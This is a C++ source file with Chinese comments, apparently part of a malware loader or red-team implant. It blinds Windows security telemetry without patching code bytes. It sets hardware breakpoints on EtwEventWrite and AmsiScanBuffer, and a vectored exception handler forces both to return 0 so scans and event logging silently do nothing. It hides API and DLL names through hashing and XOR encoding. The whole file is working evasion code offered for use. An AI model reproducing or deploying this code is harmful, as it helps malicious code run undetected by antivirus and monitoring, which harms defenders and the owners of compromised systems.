// ============================================================================
// Evasion.cpp —— patchless AMSI / ETW 抑制（硬件断点 + VEH）
//
// 与"往 ntdll/amsi 的代码段写字节"的区别：一个字节都不改 -> 过代码段完整性校验，
// 且不产生"写代码段"的内核事件。
//   DR0 = ntdll!EtwEventWrite，DR1 = amsi!AmsiScanBuffer（执行断点，命中在函数入口前）
//   VEH 收到 EXCEPTION_SINGLE_STEP 时把 RIP 改成返回地址、RSP+8、RAX=0
//   -> 相当于"函数被调用后立刻返回 0"。
//
// 调试寄存器是每线程的，而 SetThreadContext 不能作用于调用者自己：
// 这里起一个辅助线程，通过线程句柄修改**主线程**的 CONTEXT（主线程阻塞在
// WaitForSingleObject，醒来时 DR 已生效）。
//
// 构建条件：IAT Hiding 构建没有这些 Win32 导入，整份实现退化为桩函数
// （PatchlessAmsiEtw 返回 FALSE -> 调用方自动退回字节补丁）。
// ============================================================================

#include <windows.h>
#include "Evasion.h"
#include "ApiLoader.h"
#include "ProcLoader.h"
#include "utils.h"

#if defined(_WIN64) && !defined(IAT_HIDING) && !defined(NO_AMSI_ETW_PATCH) && !defined(LEGACY_AMSI_BYTEPATCH)
/* 只实现 x64：32 位 CONTEXT 里的字段是 Eip/Esp/Eax，且 DR 断点在 Wow64 下行为不同；
   x86 构建直接退化为桩 -> 调用方自动走字节补丁。 */

static PVOID g_EtwTarget  = NULL;
static PVOID g_AmsiTarget = NULL;
static PVOID g_VehHandle  = NULL;
static volatile LONG g_Hits = 0;

typedef PVOID (NTAPI* pfnRtlAddVectoredExceptionHandler)(ULONG, PVOID);

static pfnRtlAddVectoredExceptionHandler pRtlAddVEH = NULL;

static DWORD WINAPI ArmWorker(LPVOID param)
{
	HANDLE hTarget = (HANDLE)param;
	CONTEXT ctx;
	memset(&ctx, 0, sizeof(ctx));
	ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

	if (!GetThreadContext(hTarget, &ctx))
		return 1;

	if (g_EtwTarget) {
		ctx.Dr0 = (DWORD64)(ULONG_PTR)g_EtwTarget;
		ctx.Dr7 |= 0x1;                 /* L0 = 1，局部断点 0 使能 */
	}
	if (g_AmsiTarget) {
		ctx.Dr1 = (DWORD64)(ULONG_PTR)g_AmsiTarget;
		ctx.Dr7 |= 0x4;                 /* L1 = 1，局部断点 1 使能 */
	}

	SetThreadContext(hTarget, &ctx);
	return 0;
}

static VOID ArmCurrentThread(void)
{
	HANDLE hSelf = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
	                          FALSE, GetCurrentThreadId());
	if (!hSelf)
		return;

	HANDLE hWorker = CreateThread(NULL, 0, ArmWorker, hSelf, 0, NULL);
	if (hWorker) {
		WaitForSingleObject(hWorker, 2000);
		CloseHandle(hWorker);
	}
	CloseHandle(hSelf);
}

static LONG NTAPI VexHandler(PEXCEPTION_POINTERS pEx)
{
	if (pEx->ExceptionRecord->ExceptionCode != (DWORD)0x80000004L)  /* STATUS_SINGLE_STEP */
		return EXCEPTION_CONTINUE_SEARCH;

	PVOID rip = (PVOID)(ULONG_PTR)pEx->ContextRecord->Rip;

	if (rip == g_EtwTarget || rip == g_AmsiTarget) {
		/* 模拟"调用后立刻返回 0"：不执行函数体 */
		pEx->ContextRecord->Rip = *(ULONG_PTR*)(ULONG_PTR)pEx->ContextRecord->Rsp;
		pEx->ContextRecord->Rsp += sizeof(ULONG_PTR);
		pEx->ContextRecord->Rax = 0;
		g_Hits++;
		return EXCEPTION_CONTINUE_EXECUTION;
	}

	return EXCEPTION_CONTINUE_SEARCH;
}

ULONG PatchlessGetHitCount(void)
{
	return (ULONG)g_Hits;
}

BOOL PatchlessAmsiEtw(void)
{
	HMODULE hNtdll = GetModuleAddress(HASH_LIB_NTDLL);
	if (!hNtdll)
		return FALSE;

	pRtlAddVEH = (pfnRtlAddVectoredExceptionHandler)ApiWin->GetProcAddress(hNtdll, "RtlAddVectoredExceptionHandler");
	if (!pRtlAddVEH)
		return FALSE;

	/* 目标一：ntdll!EtwEventWrite（按 djb2 哈希取，二进制里没有明文函数名） */
	g_EtwTarget = GetSymbolAddress(hNtdll, HASH_FUNC_ETWEVENTWRITE);

	/* 目标二：amsi!AmsiScanBuffer —— amsi.dll 名字用 HdChrA 编码 */
	{
		char amsiName[10];
		amsiName[0] = HdChrA('a'); amsiName[1] = HdChrA('m'); amsiName[2] = HdChrA('s');
		amsiName[3] = HdChrA('i'); amsiName[4] = HdChrA('.'); amsiName[5] = HdChrA('d');
		amsiName[6] = HdChrA('l'); amsiName[7] = HdChrA('l'); amsiName[8] = 0;
		for (int i = 0; i < 8; i++)   /* 只解有效字符，别把结尾 0 也异或掉 */
			amsiName[i] = HdChrA(amsiName[i]);

		HMODULE hAmsi = ApiWin->LoadLibraryA(amsiName);
		if (hAmsi)
			g_AmsiTarget = GetSymbolAddress(hAmsi, HASH_FUNC_AMSISCANBUFFER);
	}

	if (!g_EtwTarget && !g_AmsiTarget)
		return FALSE;

	g_VehHandle = pRtlAddVEH(1 /*FIRST*/, (PVOID)VexHandler);
	if (!g_VehHandle)
		return FALSE;

	ArmCurrentThread();
	return TRUE;
}

#else   /* x86 / IAT Hiding / 关闭 / 旧字节补丁构建：退化为桩 */

BOOL  PatchlessAmsiEtw(void)    { return FALSE; }
ULONG PatchlessGetHitCount(void) { return 0; }

#endif
